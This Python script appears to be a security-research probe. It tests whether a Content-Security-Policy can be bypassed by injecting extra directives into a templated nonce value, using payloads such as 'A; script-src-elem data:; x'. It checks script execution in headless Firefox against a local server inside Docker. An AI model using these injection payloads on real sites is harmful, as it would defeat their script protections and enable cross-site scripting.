#!/usr/bin/env python3
from __future__ import annotations

import argparse
import json
import shutil
import subprocess
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import quote


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "68_csp_quote_free_directive_injection_probe.json"
TEXT_OUT = ROOT / "68_csp_quote_free_directive_injection_probe.out"
IMAGE = "xdd-codex08:latest"


def templated(payload: str) -> str:
    return (
        "default-src 'none'; "
        f"script-src 'nonce-{payload}'; "
        "img-src 'self'; connect-src 'self'; base-uri 'none'; object-src 'none'"
    )


CASES = {
    "baseline_nonce_only": templated("A"),
    "data_no_terminator": templated("A; script-src-elem data:"),
    "data_terminated_unknown": templated("A; script-src-elem data:; x"),
    "data_and_self_terminated": templated("A; script-src-elem data: 'self'; x"),
    "http_terminated_unknown": templated("A; script-src-elem http:; x"),
    "unsafe_no_quotes": templated("A; script-src-elem unsafe-inline; x"),
    "nonce_no_quotes": templated("A; script-src-elem nonce-A; x"),
    "quoted_unsafe_control": templated("A; script-src-elem 'unsafe-inline"),
}


def run_host() -> int:
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        "xdd-codex08-csp68",
        "-v",
        f"{ROOT}:/work",
        "-w",
        "/work",
        IMAGE,
        "python3",
        "/work/68_csp_quote_free_directive_injection_probe.py",
        "--inside",
    ]
    p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=90)
    if p.returncode != 0:
        TEXT_OUT.write_text("# csp quote-free directive injection probe\nhost docker run failed\n" + p.stdout + "\n" + p.stderr)
        print(TEXT_OUT.read_text())
        return p.returncode
    print(p.stdout, end="")
    if p.stderr:
        print(p.stderr, end="")
    return 0


class Handler(BaseHTTPRequestHandler):
    server_version = "CodexCSP68/1.0"
    hits: list[str] = []

    def log_message(self, fmt, *args):
        return

    def do_GET(self):
        if self.path.startswith("/hit/"):
            hit = self.path.split("/", 2)[2].split("?", 1)[0]
            self.hits.append(hit)
            self.send_response(204)
            self.end_headers()
            return
        if not self.path.startswith("/case/"):
            self.send_response(404)
            self.end_headers()
            return
        label = self.path.split("/", 2)[2].split("?", 1)[0]
        data_js = quote(f"new Image().src='/hit/{label}-data?t='+Date.now()", safe="")
        body = f"""<!doctype html>
<meta charset="utf-8">
<title>{label}</title>
<script src="data:text/javascript,{data_js}"></script>
<script>
new Image().src = "/hit/{label}-inline?t=" + Date.now();
</script>
<p>{label}</p>
""".encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Security-Policy", CASES[label])
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def run_inside() -> int:
    server = ThreadingHTTPServer(("127.0.0.1", 8768), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    firefox = shutil.which("firefox-esr") or shutil.which("firefox")
    results = []
    for label, csp in CASES.items():
        Handler.hits.clear()
        with tempfile.TemporaryDirectory(prefix="csp68-prof-") as profile:
            cmd = [
                firefox or "firefox-esr",
                "--headless",
                "--new-instance",
                "--no-remote",
                "--profile",
                profile,
                "--screenshot",
                f"/tmp/csp68-{label}.png",
                f"http://127.0.0.1:8768/case/{label}",
            ]
            try:
                p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=10)
                timed_out = False
            except subprocess.TimeoutExpired as exc:
                p = subprocess.CompletedProcess(cmd, 124, stdout=exc.stdout or "", stderr=exc.stderr or "timeout")
                timed_out = True
        time.sleep(0.2)
        hits = list(Handler.hits)
        results.append(
            {
                "label": label,
                "hits": hits,
                "data_hit": f"{label}-data" in hits,
                "inline_hit": f"{label}-inline" in hits,
                "returncode": p.returncode,
                "timed_out": timed_out,
                "csp": csp,
                "stderr_head": (p.stderr or "")[:500],
            }
        )
    server.shutdown()
    summary = {
        "firefox": firefox,
        "results": results,
        "data_exec_labels": [r["label"] for r in results if r["data_hit"]],
        "inline_exec_labels": [r["label"] for r in results if r["inline_hit"]],
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# csp quote-free directive injection probe",
        f"firefox={firefox}",
        "data_exec_labels=" + json.dumps(summary["data_exec_labels"]),
        "inline_exec_labels=" + json.dumps(summary["inline_exec_labels"]),
    ]
    for r in results:
        lines.append(f"{r['label']}: data={r['data_hit']} inline={r['inline_hit']} hits={r['hits']} csp={r['csp']!r}")
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--inside", action="store_true")
    args = parser.parse_args()
    return run_inside() if args.inside else run_host()


if __name__ == "__main__":
    raise SystemExit(main())
